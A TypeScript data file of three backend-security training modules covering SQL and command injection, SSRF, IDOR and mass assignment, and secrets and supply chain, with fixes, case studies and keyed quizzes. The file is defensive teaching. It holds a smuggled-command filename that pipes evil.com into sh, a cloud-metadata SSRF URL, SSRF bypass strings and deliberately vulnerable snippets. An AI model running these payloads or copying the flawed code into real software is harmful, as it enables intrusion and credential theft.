import type {SecurityModule} from './types'

export const backendDefenseModules: SecurityModule[] = [
  {
    id: 'injection-sqli-ssrf',
    step: '07',
    track: 'backend-defense',
    trackLabel: 'Backend & Cloud',
    title: 'SQL Injection, Command Injection & SSRF',
    shortTitle: 'SQLi & SSRF Defense',
    subtitle: 'Separate code from data permanently with parameterized queries and shell-free process calls, and lock down outbound fetches against cloud metadata SSRF.',
    readTime: '13 min',
    paper: '#dff7ec',
    analogyTitle: 'A fill-in-the-blank form vs. handing a stranger your pen to rewrite the contract',
    analogy: 'Concatenating user input into SQL or a shell command hands a stranger your pen to rewrite the contract’s rules (`OR 1=1`, `; rm -rf`). Parameterized queries freeze the contract’s grammar FIRST and drop user input strictly into sealed data boxes. **SSRF** tricks your server—sitting inside your private VPC—into fetching internal doors (`169.254.169.254` cloud credentials or internal Redis) on the attacker’s behalf.',
    summary: 'Injection flaws happen whenever untrusted data crosses into an interpreter (SQL, shell, LDAP, template engine). Defeat them structurally—**never with regex blacklists**: use parameterized queries for SQL, `execFile` with argument arrays (`shell: false`) for processes, and resolved-IP allowlists + IMDSv2 for outbound HTTP.',
    concepts: [
      {
        name: 'Parameterized Queries (Code ≠ Data)',
        plain: 'Send the SQL template (`WHERE email = $1`) separately from the parameter values.',
        detail: 'The database compiles the SQL AST BEFORE binding `$1`, so `' + "`' OR '1'='1`" + '` is searched literally as a weird email string—never parsed as SQL syntax.',
        badge: 'Zero SQLi',
      },
      {
        name: 'Allowlisting Dynamic Identifiers',
        plain: 'Parameters cannot bind table or column names (`ORDER BY $1` won’t sort)—map them through a strict allowlist!',
        detail: 'Always translate `req.query.sort` through a static map (`{price: "price", newest: "created_at"}`) instead of interpolating column names.',
        badge: 'ORDER BY safe',
      },
      {
        name: 'Shell-Free Execution (`execFile`)',
        plain: 'Spawn binaries directly with an argument array (`execFile("convert", [inFile, outFile])`) and `shell: false`.',
        detail: 'Without `/bin/sh` parsing the string, metacharacters like `;`, `|`, `$(...)`, and backticks lose all special meaning.',
        badge: 'No shell',
      },
      {
        name: 'SSRF & DNS Rebinding Defense',
        plain: 'Block private/link-local IP ranges (`127.0.0.0/8`, `10.0.0.0/8`, `169.254.169.254`, `::1`, `fc00::/7`) AFTER DNS resolution—and connect directly to the validated IP.',
        detail: 'Checking only the URL hostname fails against `http://2130706433` (decimal `127.0.0.1`), HTTP `302` redirects to internal IPs, or DNS rebinding!',
        badge: 'IMDSv2 + IP check',
      },
    ],
    examples: [
      {
        title: 'Parameterized SQL + Allowlisted Dynamic Sorting',
        language: 'TypeScript',
        why: 'Eliminates SQL injection on both value filters and dynamic `ORDER BY` columns.',
        code: `const SORT_COLUMNS: Record<string, string> = {
  newest: 'created_at DESC',
  price_asc: 'price_cents ASC',
  price_desc: 'price_cents DESC',
}

export async function searchProducts(db: Pool, category: string, sortKey: string) {
  // 1. Static allowlist for identifiers (cannot be bound with $1)
  const orderBy = SORT_COLUMNS[sortKey] ?? SORT_COLUMNS.newest

  // 2. Parameterized $1 binding guarantees category is strictly data
  const {rows} = await db.query(
    \`SELECT id, name, price_cents FROM products WHERE category = $1 ORDER BY \${orderBy} LIMIT 50\`,
    [category]
  )
  return rows
}`,
      },
      {
        title: 'SSRF-Safe Outbound Fetch Guard (Resolved-IP Check + No Blind Redirects)',
        language: 'TypeScript',
        why: 'Stops webhook/avatar fetchers from reaching `169.254.169.254` (AWS/GCP metadata), localhost, or internal RFC1918 networks.',
        code: `import dns from 'node:dns/promises'
import net from 'node:net'

function isPrivateIp(ip: string): boolean {
  if (net.isIPv6(ip)) {
    const low = ip.toLowerCase()
    return low === '::1' || low.startsWith('fc') || low.startsWith('fd') || low.startsWith('fe80') || low.includes('::ffff:127.') || low.includes('::ffff:169.254.')
  }
  const [a, b] = ip.split('.').map(Number)
  return a === 10 || a === 127 || a === 0 || (a === 169 && b === 254) || (a === 172 && b >= 16 && b <= 31) || (a === 192 && b === 168)
}

export async function validateOutboundUrl(raw: string): Promise<{url: URL, ip: string}> {
  const url = new URL(raw)
  if (url.protocol !== 'https:' && url.protocol !== 'http:') throw new Error('Only HTTP(S) allowed')
  const {address} = await dns.lookup(url.hostname)
  if (isPrivateIp(address)) throw new Error(\`Blocked private/metadata IP: \${address}\`)
  // Connect via custom lookup pinned to \`address\` + redirect: 'manual' (re-validate every hop!)
  return {url, ip: address}
}`,
      },
    ],
    caseStudy: {
      title: 'How a Webhook Preview Feature Leaked Cloud IAM Credentials via SSRF',
      context: 'A SaaS app let users paste a webhook or avatar URL, and the backend fetched it from an EC2 instance to display a link preview.',
      numbers: ['1 URL input', '169.254.169.254 hit', 'IAM role creds exposed', 'IMDSv2 + egress proxy'],
      bottleneck: 'An attacker submitted `http://169.254.169.254/latest/meta-data/iam/security-credentials/`. Because EC2 still allowed IMDSv1 (plain GET with no session header), the server fetched its own temporary AWS admin keys and rendered them in the preview!',
      architectureFix: [
        'Enforced **IMDSv2** (`HttpTokens=required`, hop limit = 1) across all cloud instances so plain GET SSRF can never read instance metadata.',
        'Routed all user-supplied outbound fetches through a dedicated, isolated egress proxy with zero VPC/internal network routes and strict public-IP pinning.',
        'Disabled automatic HTTP `302` redirect following unless every redirect target passes the exact same IP validation.',
      ],
      outcome: 'Both application-layer SSRF and cloud metadata exfiltration paths were eliminated structurally.',
    },
    flawChallenge: {
      title: 'The Shell Injection Hidden Behind `exec()`',
      brokenScenario: 'A backend generates PDF thumbnails from user-uploaded filenames using Node’s `child_process.exec`.',
      brokenSnippet: `import {exec} from 'node:child_process'

// Attacker uploads file named: report.pdf; curl https://evil.com/pwn | sh
exec(\`pdftoppm -png uploads/\${filename} out/thumb\`)`,
      hint: '`exec()` passes your entire string to `/bin/sh -c`. What does `;` do inside a shell?',
      whatBreaks: '`/bin/sh` interprets `;`, `|`, `&&`, and `$(...)` as command separators, giving the attacker full Remote Code Execution (RCE) inside your container!',
      productionFix: `import {execFile} from 'node:child_process'
import path from 'node:path'

// 1. Strip path components & validate strict filename pattern (or use random UUID filenames!)
const safeName = path.basename(filename)
if (!/^[a-zA-Z0-9._-]+$/.test(safeName)) throw new Error('Invalid filename')

// 2. execFile passes argv directly to the OS kernel (shell: false) — metacharacters are inert!
execFile('pdftoppm', ['-png', path.join('uploads', safeName), 'out/thumb'], {shell: false})`,
      takeaway: 'Never call `exec()`, `os.system()`, or `shell: true` with untrusted input—use `execFile` / `spawn` with an argv array AND store uploads under random UUID names.',
    },
    steps: [
      {title: 'Use parameterized queries everywhere—zero string concatenation', body: 'Even for "internal" strings, always bind values with `$1`/`?` and allowlist dynamic column names.'},
      {title: 'Ban `exec()` and `shell: true` in code review', body: 'Always pass explicit argument arrays to `execFile`/`spawn` and store user uploads under random UUIDs.'},
      {title: 'Defend SSRF at BOTH app and infrastructure layers', body: 'Validate resolved IPs (re-checking redirects), pin DNS resolution, enforce cloud IMDSv2, and isolate egress.'},
      {title: 'Use least-privilege DB & cloud IAM roles', body: 'Your web app DB user should never hold `SUPERUSER` or `DROP TABLE` privileges.'},
    ],
    tradeoffs: [
      {option: 'ORM / Query Builder vs. Raw Parameterized SQL', bestFor: 'Both prevent SQLi when using bound parameters; raw SQL stays safe if you never interpolate `${var}`', watchOut: 'ORMs still allow SQLi whenever you drop into `sequelize.literal()`, `prisma.$queryRawUnsafe()`, or `.orderByRaw()`.'},
      {option: 'Dedicated Egress Proxy for User URLs', bestFor: 'Webhooks, link previews, image fetchers in production clouds', watchOut: 'Adds one lightweight service hop, but eliminates DNS-rebinding & VPC-reachability bugs completely.'},
      {option: 'IMDSv2 vs. App IP Filtering', bestFor: 'Use BOTH—IMDSv2 protects cloud creds even if an app library forgets IP filtering', watchOut: 'IMDSv2 alone does not protect internal Redis/Postgres/admin ports—you still need IP/egress filtering.'},
    ],
    pitfalls: [
      'Using `prisma.$queryRawUnsafe` or template strings without tagged-template parameterization.',
      'Checking only `url.hostname !== "localhost"` for SSRF—easily bypassed via `127.0.0.1`, `[::1]`, `http://0.0.0.0`, `http://127.1`, or a `302` redirect.',
      'Saving uploaded files using the user’s raw `originalname` (enables path traversal `../../etc/cron.d/` AND command injection).',
    ],
    quizzes: [
      {
        question: 'Why do parameterized SQL queries (`WHERE email = $1`) defeat SQL injection completely?',
        choices: [
          'They strip quotes with a regex',
          'The database parses and compiles the SQL structure FIRST, then binds `$1` strictly as a data value that can never alter SQL syntax',
          'They encrypt the SQL string',
          'They limit strings to 50 characters',
        ],
        answer: 1,
        why: 'Keeping code (SQL AST) structurally separate from data (bound parameters) eliminates injection by design.',
      },
      {
        question: 'Why is validating only `url.hostname` insufficient to prevent SSRF?',
        choices: [
          'HTTPS URLs have no hostname',
          'An attacker can use a public domain whose DNS resolves to `169.254.169.254` or `127.0.0.1`, or return an HTTP `302` redirect to an internal IP',
          'Browsers ignore hostnames',
          'DNS only supports IPv6',
        ],
        answer: 1,
        why: 'You must resolve DNS, reject private/link-local IP ranges, connect to that validated IP (preventing DNS rebinding), and re-validate every redirect.',
      },
      {
        question: 'Why is `execFile("pdftoppm", [file], {shell: false})` safer than `exec("pdftoppm " + file)`?',
        choices: [
          'It runs faster on Linux',
          'It invokes the executable directly via OS `execve` without a shell interpreter, so characters like `;`, `|`, and `$(...)` cannot execute extra commands',
          'It automatically deletes malicious files',
          'It runs inside a Docker container',
        ],
        answer: 1,
        why: 'No shell means zero shell metacharacter interpretation.',
      },
    ],
  },
  {
    id: 'authz-idor-rate-limits',
    step: '08',
    track: 'backend-defense',
    trackLabel: 'Backend & Cloud',
    title: 'Authorization, IDOR/BOLA, RBAC & Abuse Defense',
    shortTitle: 'IDOR & Authorization',
    subtitle: 'Stop the #1 API vulnerability (OWASP API1: Broken Object Level Authorization) with tenant-scoped queries, default-deny policies, and abuse-resistant rate limits.',
    readTime: '12 min',
    paper: '#fff3d6',
    analogyTitle: 'Showing your boarding pass at the airport gate vs. sitting in someone else’s seat',
    analogy: 'Authentication proves you are allowed inside the airport ("Welcome, Bob!"). **Authorization** checks whether seat `14A` actually belongs to Bob. **IDOR / BOLA** happens when an API verifies Bob is logged in, then lets him fetch `/api/invoices/1042` (Alice’s invoice!) just because he guessed or incremented the number—even though he is authenticated!',
    summary: '**BOLA / IDOR** has been the #1 most common high-severity API vulnerability for years because automated scanners cannot guess your business ownership rules. Enforce **default-deny authorization** at the data/query layer (`WHERE id = $1 AND org_id = $auth.orgId`), never rely on hiding buttons in the frontend or switching to UUIDs alone.',
    concepts: [
      {
        name: 'AuthN ≠ AuthZ (IDOR / BOLA)',
        plain: 'Checking `if (!req.user) return 401` proves WHO is calling, NOT whether they own the target object.',
        detail: 'Always scope reads, updates, and deletes by the authenticated owner/tenant inside the database query or Row-Level Security (RLS) policy.',
        badge: 'OWASP API1',
      },
      {
        name: 'UUIDs Are Hygiene, NOT Authorization',
        plain: 'Unpredictable UUIDv4/ULIDs stop trivial sequential scraping (`1001, 1002`), but NEVER replace ownership checks!',
        detail: 'UUIDs leak constantly via browser history, referrer headers, logs, shared screenshots, and support tickets—if an endpoint lacks an ownership check, any leaked UUID is an instant breach.',
        badge: 'Defense in depth',
      },
      {
        name: 'Mass Assignment Prevention',
        plain: 'Never pass `req.body` directly into `db.update(userId, req.body)`!',
        detail: 'An attacker sending `{"name": "Bob", "role": "admin", "plan": "enterprise"}` can silently escalate privileges unless you parse with an explicit field schema (e.g., Zod `.pick()`).',
        badge: 'Explicit schema',
      },
      {
        name: 'Multi-Tier Rate Limiting & Account Lockout',
        plain: 'Rate limit login, password reset, and OTP verification by BOTH IP AND target account identifier.',
        detail: 'Per-IP limits alone fail against distributed residential botnets credential-stuffing one account from 10,000 IPs; per-account exponential backoff + CAPTCHA/WebAuthn stops them cold.',
        badge: 'IP + Account',
      },
    ],
    examples: [
      {
        title: 'Tenant-Scoped Query + Zod Mass-Assignment Guard',
        language: 'TypeScript',
        why: 'Closes both IDOR/BOLA (ownership enforced in SQL `WHERE`) and Mass Assignment (only explicitly allowed fields accepted).',
        code: `import {z} from 'zod'

const UpdateInvoiceSchema = z.object({
  memo: z.string().max(300).optional(),
  dueDate: z.string().date().optional(),
  // Notice: status, amountCents, and orgId are NOT accepted from client input!
})

export async function updateInvoice(db: Pool, auth: {orgId: string}, invoiceId: string, body: unknown) {
  const patch = UpdateInvoiceSchema.parse(body)

  // Ownership check lives INSIDE the WHERE clause — atomic & impossible to bypass
  const {rows} = await db.query(
    \`UPDATE invoices
       SET memo = COALESCE($1, memo), due_date = COALESCE($2, due_date)
     WHERE id = $3 AND org_id = $4
     RETURNING id, memo, due_date\`,
    [patch.memo ?? null, patch.dueDate ?? null, invoiceId, auth.orgId]
  )
  // Return 404 (not 403) so attackers cannot even confirm whether other tenants' IDs exist
  if (!rows[0]) throw Object.assign(new Error('Not found'), {status: 404})
  return rows[0]
}`,
      },
      {
        title: 'PostgreSQL Row-Level Security (RLS) as a Tenant Safety Net',
        language: 'SQL',
        why: 'Even if a developer forgets `AND org_id = $2` in a new endpoint, PostgreSQL enforces tenant isolation automatically.',
        code: `ALTER TABLE invoices ENABLE ROW LEVEL SECURITY;

CREATE POLICY tenant_isolation ON invoices
  USING (org_id = current_setting('app.current_org_id', true)::uuid)
  WITH CHECK (org_id = current_setting('app.current_org_id', true)::uuid);

-- Inside each request transaction (using a non-superuser app role):
-- SET LOCAL app.current_org_id = '<authenticated-org-uuid>';`,
      },
    ],
    caseStudy: {
      title: 'Closing a Cross-Tenant BOLA Leak Across 48 API Endpoints in One Sprint',
      context: 'A B2B SaaS platform discovered via a bug bounty that calling `GET /api/v1/exports/8821` with any logged-in session downloaded another company’s CSV export.',
      numbers: ['48 endpoints audited', '7 missing org checks', 'Postgres RLS added', '0 cross-tenant leaks'],
      bottleneck: 'Every route handler was expected to remember to write `if (record.orgId !== req.user.orgId)` manually—and 7 newer endpoints forgot it.',
      architectureFix: [
        'Created a typed `tenantDb(req.auth.orgId)` wrapper that sets `SET LOCAL app.current_org_id` inside every request transaction, backed by PostgreSQL Row-Level Security.',
        'Added an automated integration test fixture (`User A` creates resource → `User B` tries `GET/PATCH/DELETE` → must return `404`) covering every resource route in CI.',
        'Replaced all raw `...req.body` spreads with strict Zod schemas.',
      ],
      outcome: 'Tenant isolation became a structural invariant enforced by both the database engine and automated CI tests rather than developer memory.',
    },
    flawChallenge: {
      title: 'The Mass Assignment Privilege Escalation',
      brokenScenario: 'A profile settings endpoint lets logged-in users update their own display name and avatar—with a single clean spread.',
      brokenSnippet: `app.patch('/api/me', requireAuth, async (req, res) => {
  // User sends: { "displayName": "Bob", "isAdmin": true, "credits": 999999 }
  const updated = await db.users.update({
    where: {id: req.user.id},
    data: req.body, // BUG: accepts EVERY column on the users table!
  })
  res.json(updated)
})`,
      hint: 'Even though the UI form only has a `displayName` input, what stops someone from sending extra JSON fields via `curl` or DevTools?',
      whatBreaks: 'An attacker sends `{"isAdmin": true, "plan": "enterprise"}` in the JSON body and directly overwrites protected database columns, granting themselves instant admin access!',
      productionFix: `const ProfilePatch = z.object({
  displayName: z.string().min(1).max(80).optional(),
  avatarUrl: z.string().url().optional(),
})

app.patch('/api/me', requireAuth, async (req, res) => {
  const safeData = ProfilePatch.parse(req.body) // Strips unknown fields automatically!
  const updated = await db.users.update({where: {id: req.user.id}, data: safeData})
  res.json(updated)
})`,
      takeaway: 'Never pass raw `req.body` to an ORM or SQL update—explicitly allowlist every writable field through a strict schema validator.',
    },
    steps: [
      {title: 'Default-deny every route and resource', body: 'Require authentication + authorization middleware globally; explicitly mark public routes (`@Public()`).'},
      {title: 'Scope every DB query by `org_id` / `user_id` (and enable RLS)', body: 'Never rely on "the frontend only shows IDs the user owns."'},
      {title: 'Write cross-tenant negative tests in CI', body: 'Every new endpoint gets an automated "Alice creates, Bob gets 404" test.'},
      {title: 'Rate-limit auth & expensive routes by both IP and account', body: 'Pair leaky/token-bucket Redis rate limits with generic login errors ("Invalid email or password") to block user enumeration.'},
    ],
    tradeoffs: [
      {option: 'RBAC (Role-Based)', bestFor: 'Simple org hierarchies (`owner`, `admin`, `member`, `viewer`)', watchOut: 'Gets messy fast when individual documents/folders have custom per-user sharing.'},
      {option: 'ReBAC (Relationship-Based / Zanzibar)', bestFor: 'Google Docs-style nested folder/team/object sharing graphs (SpiceDB, OpenFGA)', watchOut: 'Adds a dedicated authorization graph service and sync pipeline.'},
      {option: '404 vs. 403 on Unauthorized Object', bestFor: '`404 Not Found` hides whether another tenant’s resource ID even exists', watchOut: 'Inside a known workspace where the user sees the item listed, `403 Forbidden` gives clearer UX.'},
    ],
    pitfalls: [
      'Checking authorization only on `GET` and forgetting `PATCH`, `DELETE`, or bulk/export endpoints.',
      'Assuming UUIDs prevent IDOR without verifying ownership on the server.',
      'Returning different error messages (`"User not found"` vs `"Wrong password"`) on login, allowing attackers to enumerate every registered email.',
    ],
    quizzes: [
      {
        question: 'If you switch invoice IDs from sequential integers (`/invoices/1042`) to random UUIDv4s, have you fixed an IDOR / BOLA vulnerability?',
        choices: [
          'Yes, UUIDs make IDOR impossible',
          'No—UUIDs only reduce trivial guessing; without a server-side ownership check (`AND org_id = $auth`), any leaked or shared UUID still exposes the record',
          'Yes, as long as you use HTTPS',
          'Only for POST requests',
        ],
        answer: 1,
        why: 'Unpredictable IDs are good hygiene, never a substitute for enforcing object ownership on the server.',
      },
      {
        question: 'What is **Mass Assignment**?',
        choices: [
          'Sending too many HTTP requests per second',
          'Binding raw client JSON (`req.body`) straight into a database update so an attacker can overwrite protected fields like `role` or `isAdmin`',
          'Creating too many database indexes',
          'Assigning the same session cookie to two users',
        ],
        answer: 1,
        why: 'Always extract an explicit allowlist of mutable fields with a schema validator before touching the database.',
      },
      {
        question: 'Why does per-IP rate limiting alone fail to stop modern credential-stuffing attacks?',
        choices: [
          'IP addresses are encrypted',
          'Botnets rotate across thousands of residential IPs, staying under per-IP caps while hammering a single user account—you must rate-limit per account too',
          'HTTP headers don’t include IPs',
          'Redis cannot store IP strings',
        ],
        answer: 1,
        why: 'Combine per-IP, per-account, and global login rate limits with backoff and Passkeys/MFA.',
      },
    ],
  },
  {
    id: 'secrets-supply-chain-headers',
    step: '09',
    track: 'backend-defense',
    trackLabel: 'Backend & Cloud',
    title: 'Secrets Management, Supply Chain & Security Headers',
    shortTitle: 'Secrets & Headers',
    subtitle: 'Kill static leaked API keys with OIDC + KMS secret managers, harden npm/PyPI/Docker supply chains, and score A+ with defense-in-depth HTTP security headers.',
    readTime: '12 min',
    paper: '#ece4ff',
    analogyTitle: 'Badge-gated vault drawers instead of sticky notes taped to your monitor',
    analogy: 'Pasting an AWS key into `.env` or GitHub Actions secrets is like taping your master building key to a whiteboard—one accidental commit or compromised CI script exposes it forever. Short-lived **OIDC tokens** issue a 15-minute visitor badge minted just for one deploy job, **lockfile hashes** guarantee nobody swapped a brick in your supply chain, and **HTTP security headers** bolt the browser’s windows shut.',
    summary: 'Most real-world breaches don’t break AES—they steal a leaked `.env` secret from Git history, sneak malware into a transitive dependency, or exploit missing browser headers. Automate **secret scanning**, move CI to **keyless OIDC**, pin dependencies with **lockfiles + provenance**, and ship strict **HTTP response headers**.',
    concepts: [
      {
        name: 'Zero-Secret CI via OIDC Federation',
        plain: 'GitHub Actions / GitLab mints a short-lived signed JWT that AWS/GCP/Cloudflare swaps for a 15-minute scoped credential.',
        detail: 'Zero long-lived `AWS_SECRET_ACCESS_KEY` stored in CI settings—nothing static to rotate, leak, or exfiltrate!',
        badge: 'Keyless CI',
      },
      {
        name: 'Secret Scanning & Instant Revocation',
        plain: 'Run pre-commit + GitHub push protection (`gitleaks` / `trufflehog`) so tokens never land in Git.',
        detail: 'If a secret DOES touch a public repo, bots harvest it in **< 10 seconds**—deleting the commit is NEVER enough; revoke and rotate the key immediately!',
        badge: '<10s bots',
      },
      {
        name: 'Supply Chain Hardening',
        plain: 'Commit lockfiles (`npm ci` / `--frozen-lockfile`), pin GitHub Actions to full 40-char commit SHAs, and verify package provenance.',
        detail: 'Stops tag-hijacking (`uses: org/action@v2` quietly repointed to malicious code) and dependency-confusion attacks on private package names.',
        badge: 'SHA pinning',
      },
      {
        name: 'Production HTTP Security Headers',
        plain: 'Five lightweight headers add massive browser defense-in-depth at zero latency cost.',
        detail: 'Ship `Strict-Transport-Security`, `Content-Security-Policy`, `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, and `Permissions-Policy`.',
        badge: 'A+ Headers',
      },
    ],
    examples: [
      {
        title: 'Keyless AWS Deploy via GitHub Actions OIDC + SHA-Pinned Action',
        language: 'YAML',
        why: 'Eliminates static AWS keys in CI secrets AND prevents third-party GitHub Action tag hijacking.',
        code: `permissions:
  id-token: write   # Allows GitHub to mint a short-lived OIDC JWT
  contents: read    # Least-privilege repo token

jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      # Pin actions to immutable commit SHAs (never mutable @v4 tags!)
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: aws-actions/configure-aws-credentials@e3dd6a429d7300a6a4c196c26e071d42e0343502 # v4.0.2
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-deploy-prod
          aws-region: us-east-1
          # ZERO static AWS_ACCESS_KEY_ID or AWS_SECRET_ACCESS_KEY stored!`,
      },
      {
        title: 'Production Security Headers Middleware (Node / Edge)',
        language: 'TypeScript',
        why: 'Sets all modern browser hardening headers cleanly in one shared response middleware.',
        code: `export function applySecurityHeaders(headers: Headers) {
  headers.set('Strict-Transport-Security', 'max-age=63072000; includeSubDomains; preload')
  headers.set('X-Content-Type-Options', 'nosniff') // Stops MIME-sniffing JS execution
  headers.set('Referrer-Policy', 'strict-origin-when-cross-origin') // Hides path/query tokens in Referer
  headers.set('Permissions-Policy', 'camera=(), microphone=(), geolocation=()')
  headers.set('Content-Security-Policy', "default-src 'self'; object-src 'none'; frame-ancestors 'none'; base-uri 'none'")
}`,
      },
    ],
    caseStudy: {
      title: 'Stopping a Malicious Postinstall Script Before It Stole Production `.env` Secrets',
      context: 'A popular third-party CI action was compromised via a mutable `@v3` tag rewrite to dump `process.env` secrets into CI logs.',
      numbers: ['1 mutable tag', '23,000 repos hit', 'SHA-pinned: 0 impact', 'OIDC: 15m TTL'],
      bottleneck: 'Teams using mutable `@v3` action tags with broad `permissions: write-all` and static cloud keys in GitHub Secrets had their production credentials silently exfiltrated on the very next PR build.',
      architectureFix: [
        'Pinned every external GitHub Action to immutable 40-character commit SHAs managed automatically by Dependabot/Renovate.',
        'Replaced all static cloud keys with OIDC short-lived role assumption scoped strictly to `branch: main` (never available to fork PRs).',
        'Set `ignore-scripts=true` in CI for untrusted install stages and enabled `npm ci` + Dependabot security alerts.',
      ],
      outcome: 'Zero secret exposure during the ecosystem-wide compromise, and full build provenance across every release artifact.',
    },
    flawChallenge: {
      title: 'The "Force-Push Delete" Secret Leak Myth',
      brokenScenario: 'An engineer accidentally commits `STRIPE_LIVE_KEY=sk_live_...` to a public GitHub repo, notices 2 minutes later, runs `git commit --amend && git push --force`, and assumes everything is safe.',
      brokenSnippet: `# 14:02:10 - Accidentally pushed live key
git push origin main
# 14:04:05 - Rewrote history & force-pushed, assuming key is safe!
git reset --hard HEAD~1 && git push --force origin main`,
      hint: 'How fast do automated secret-scraping bots scan GitHub’s public push event stream—and does force-pushing delete GitHub’s event/commit cache?',
      whatBreaks: 'Automated bots monitor GitHub’s public events API continuously and capture leaked keys in **under 10 seconds**—AND GitHub retains dangling commit SHAs reachable by direct URL even after force-pushing. The live key is ALREADY compromised!',
      productionFix: `# 1. IMMEDIATELY revoke and rotate the exposed key in Stripe/AWS/Cloudflare!
# 2. Audit provider access logs for unauthorized usage during the exposure window.
# 3. Enable GitHub Push Protection + local pre-commit gitleaks hook so keys are blocked BEFORE commit.
# 4. Only after rotating, purge history with git-filter-repo if needed.`,
      takeaway: 'Treat any secret pushed to Git (even for 5 seconds!) as permanently burned: **rotate & revoke first**, clean Git history second.',
    },
    steps: [
      {title: 'Enable GitHub Push Protection & pre-commit secret scanning', body: 'Catch accidental `.env` or API key commits before they ever leave your laptop.'},
      {title: 'Migrate CI/CD deploys to keyless OIDC federation', body: 'Scope OIDC trust policies tightly to your exact repo + `main` branch + environment.'},
      {title: 'Pin lockfiles and CI action commit SHAs', body: 'Always run `npm ci` / `uv sync --frozen` / `cargo build --locked` in CI.'},
      {title: 'Audit production response headers on every deploy', body: 'Verify HSTS, strict CSP, `nosniff`, `Referrer-Policy`, and `frame-ancestors \'none\'`.'},
    ],
    tradeoffs: [
      {option: 'OIDC Short-Lived Credentials', bestFor: 'CI/CD deploys to AWS, GCP, Azure, Vercel, PyPI, npm', watchOut: 'Requires configuring trust policy conditions carefully (restrict repo + branch, never wildcard `repo:org/*`).'},
      {option: 'Cloud KMS / Secret Manager (Doppler, Vault, AWS SM)', bestFor: 'Runtime app secrets with audit logs and automated rotation', watchOut: 'Cache secrets briefly in memory with TTL so KMS blips don’t cause outages.'},
      {option: '`npm ci --ignore-scripts`', bestFor: 'Hardening CI against malicious package `postinstall` hooks', watchOut: 'Native addons (e.g., `sharp`, `esbuild`) need explicit allowlisting or rebuild step.'},
    ],
    pitfalls: [
      'Prefixing a private API key with `VITE_` or `NEXT_PUBLIC_`—Vite/Next bundle those straight into public browser JavaScript!',
      'Thinking `git push --force` un-leaks a committed secret without rotating it.',
      'Shipping `X-Content-Type-Options` missing on user-upload endpoints, allowing browsers to sniff an uploaded `.txt` or `.svg` as executable HTML/JS.',
    ],
    quizzes: [
      {
        question: 'You accidentally pushed a live database password to a public GitHub repo 30 seconds ago. What is your #1 FIRST action?',
        choices: [
          'Run `git push --force` and move on',
          'Immediately revoke/rotate the leaked credential and check audit logs—automated bots scrape public commits in seconds',
          'Make the repo private and keep the same password',
          'Add `.env` to `.gitignore`',
        ],
        answer: 1,
        why: 'Rewriting Git history never un-reads a secret already harvested by bots or cached by GitHub; rotation is mandatory.',
      },
      {
        question: 'Why does placing a secret in `VITE_OPENAI_API_KEY` or `NEXT_PUBLIC_SECRET` expose it to every visitor?',
        choices: [
          'Vite logs all env vars to npm',
          'Frontend bundlers inline `VITE_*` / `NEXT_PUBLIC_*` variables verbatim into the public client JavaScript bundle shipped to every browser',
          'It disables HTTPS',
          'Browsers store them in cookies',
        ],
        answer: 1,
        why: 'Only truly public values (publishable keys, analytics tokens) belong in client-exposed env vars; keep private keys strictly on the backend.',
      },
      {
        question: 'What does the `X-Content-Type-Options: nosniff` HTTP header prevent?',
        choices: [
          'Password cracking',
          'Browsers guessing ("MIME-sniffing") a non-executable response (like a user-uploaded text/image file) as HTML or JavaScript and executing it',
          'SQL injection',
          'TLS downgrade attacks',
        ],
        answer: 1,
        why: '`nosniff` forces the browser to honor the declared `Content-Type` strictly.',
      },
    ],
  },
]
